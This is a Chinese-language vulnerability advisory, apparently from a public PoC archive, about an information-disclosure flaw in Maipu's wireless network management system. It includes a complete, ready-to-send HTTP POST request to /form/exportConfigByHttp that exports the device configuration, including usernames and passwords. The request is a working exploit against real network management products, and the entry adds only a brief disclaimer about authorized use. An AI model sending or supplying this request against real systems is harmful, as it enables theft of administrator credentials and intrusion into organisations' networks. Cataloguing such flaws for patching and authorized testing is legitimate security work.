---
title: 迈普无线网络管理系统 /form/exportConfigByHttp 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: ''
product: 迈普无线网络管理系统
published: '2026-06-12'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/XjVuev3MpQuNo_krWtUwh0-jFbjldhi2U8Z5SEdYk5_wnNyBhzFwHZYgxMuUgl8ULxI03JHUoY1f6HF_T-vrT37FQZKolBl7Bva4BG13RUGiHuNlPvMtRfNJ3WnhvFhHiiJcgE0
references:
- https://cn-sec.com/archives/2993782.html
- https://www.cve.org/CVERecord?id=CVE-2020-13896
- https://cn-sec.com/archives/2913169.html
- https://avd.aquasec.com/nvd/2020/cve-2020-13896/
---

# 迈普无线网络管理系统 /form/exportConfigByHttp 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XjVuev3MpQuNo_krWtUwh0-jFbjldhi2U8Z5SEdYk5_wnNyBhzFwHZYgxMuUgl8ULxI03JHUoY1f6HF_T-vrT37FQZKolBl7Bva4BG13RUGiHuNlPvMtRfNJ3WnhvFhHiiJcgE0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：迈普无线网络管理系统
- **收录日期**：2026-06-12
- **PoC 状态**：Public

## 描述

迈普无线网络管理系统是迈普公司推出的网络设备集中管理解决方案，提供设备配置、监控告警、拓扑管理、固件升级等功能，广泛应用于企业园区网、无线城域网等网络管理场景。该系统在特定版本中存在信息泄露漏洞，攻击者可通过 /form/exportConfigByHttp 接口导出系统配置文件，配置文件中包含用户名、密码等敏感凭据信息。

## PoC

```http
POST /form/exportConfigByHttp HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

Download_config=%E5%AF%BC%E5%87%BA
```

独立文件：[`pocs/2026/2026_迈普无线网络管理系统-form-exportconfigbyhttp-信息泄露漏洞.http`](../../pocs/2026/2026_迈普无线网络管理系统-form-exportconfigbyhttp-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/2993782.html
- https://www.cve.org/CVERecord?id=CVE-2020-13896
- https://cn-sec.com/archives/2913169.html
- https://avd.aquasec.com/nvd/2020/cve-2020-13896/
